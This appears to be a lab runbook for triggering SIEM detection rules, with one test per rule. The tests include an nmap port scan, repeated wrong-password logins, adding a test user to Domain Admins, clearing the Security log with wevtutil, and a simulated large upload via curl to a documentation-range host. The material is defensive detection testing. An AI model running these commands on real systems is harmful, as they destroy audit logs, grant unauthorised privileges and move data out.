# Safe triggers

One documented trigger per detection. Every action stays inside the lab and touches only lab accounts and documentation-range addresses. Undo steps are listed where the trigger changes something. Screenshot file names match [EVIDENCE-TODO.md](../EVIDENCE-TODO.md).

Before each test, open Dashboard > **Threat Hunting > Events** with the filter `rule.id: 1001*` so the alert appears as it lands.

## Phase A: PA-FW1, DC-01, WEB-DMZ-01, CLIENT-01

### D1 Port scan (100110, T1046)

From the internet host (198.51.100.100):

```bash
sudo nmap -sS -Pn -p 1-100 198.51.100.10
```

Every port except 443 is denied by `any-to-any-deny-all` and logged. Expected: one 100110 alert within a minute (`ignore` suppresses repeats for 2 minutes). Screenshot: `04-alert-portscan.png`.

### D2 Brute force (100120 / 100121 / 100122, T1110)

PAN-OS: from the 7300, open `https://192.168.100.11` and sign in as `admin` with a wrong password **five times** within two minutes. Expected: 100120 on the fifth failure.

Linux (optional second source): from CLIENT-01 signed in as an IT-Admins member,

```powershell
1..5 | ForEach-Object { ssh -o NumberOfPasswordPrompts=1 labadmin@172.16.10.10 }   # type a wrong password each time
```

Expected: 100122. Screenshot: `05-alert-bruteforce.png`.

### D3 Login after brute force (100130, T1110 + T1078)

Straight after D2 on PAN-OS, sign in with the **correct** password from the same browser. Expected: 100130. Screenshot: `06-alert-login-after-bruteforce.png`.

### D4 Config change outside the change window (100140 / 100141, T1562)

Outside Monday-Friday 10:00-16:00 IST (for example 02:00, or any time at the weekend), on PA-FW1:

```
configure
set address TEST-OOW ip-netmask 10.99.99.0/24
commit
```

Expected: 100140 (weekday) or 100141 (weekend), one per config log entry. Undo: `delete address TEST-OOW`, `commit` (this also alerts, which is correct). Screenshot: `07-alert-config-change.png`. Also make the same change **inside** the window and confirm no 1001xx alert fires; note it in the README.

### D5 Threat-list destination (100150, T1071)

On the internet host, add the listed address: `sudo ip addr add 198.51.100.200/26 dev eth0`. From CLIENT-01:

```powershell
curl.exe -k --max-time 10 https://198.51.100.200/
```

Expected: 100150 when the session ends (allowed by `trust-users-to-untrust-web`). Undo: `sudo ip addr del 198.51.100.200/26 dev eth0`. Screenshot: `08-alert-threat-list.png`.

### D6 Large upload to an unusual destination (100160, T1048)

On the internet host, add an address that is not on `known-destinations` and start a TLS receiver that throws the data away:

```bash
sudo ip addr add 198.51.100.101/26 dev eth0
openssl req -x509 -newkey rsa:2048 -nodes -keyout /tmp/k.pem -out /tmp/c.pem -subj /CN=upload.test -days 1
sudo openssl s_server -accept 198.51.100.101:443 -cert /tmp/c.pem -key /tmp/k.pem -quiet > /dev/null
```

On CLIENT-01 (60 MB of zeros, above the 50 MB threshold):

```powershell
fsutil file createnew C:\Temp\upload-test.bin 62914560
curl.exe -k --max-time 60 -T C:\Temp\upload-test.bin https://198.51.100.101/
```

`curl` waits for an HTTP reply that never comes; the timeout ends the session. Expected: 100160 when PA-FW1 logs the session end. Undo: stop `s_server`, `sudo ip addr del 198.51.100.101/26 dev eth0`, delete the file. Screenshot: `09-alert-large-upload.png`.

### D7 User added to Domain Admins (100170, T1098)

On DC-01 (elevated PowerShell):

```powershell
New-ADUser -Name "test.da" -AccountPassword (Read-Host -AsSecureString "Password") -Enabled $true
Add-ADGroupMember -Identity "Domain Admins" -Members test.da
```

Expected: 100170. Undo: `Remove-ADGroupMember -Identity "Domain Admins" -Members test.da -Confirm:$false; Remove-ADUser test.da -Confirm:$false`. Screenshot: `10-alert-domain-admins.png`.

### D8 Security log cleared (100180, T1070.001)

Last test on DC-01, because it erases the Security log:

```powershell
wevtutil cl Security
```

Expected: 100180 (event 1102). Screenshot: `11-alert-log-cleared.png`.

## Phase B: FGT-BR

From the 7300, `http://192.168.100.41`:

1. Wrong `admin` password five times within two minutes: expect **100121**. Then the correct password: expect **100130**.
2. Outside the change window, on the FortiGate CLI: `config firewall address`, `edit TEST-OOW`, `set subnet 10.99.99.0 255.255.255.0`, `end`. Expect **100142** (weekday) or **100143** (weekend). Undo: `config firewall address`, `delete TEST-OOW`, `end`.

Add these to the same screenshots or as `05b-`/`07b-` files and list them in EVIDENCE-TODO.md.

## Finally

Dashboard > **Threat intelligence > MITRE ATT&CK**, time range covering the tests. Screenshot: `12-mitre-dashboard.png`.
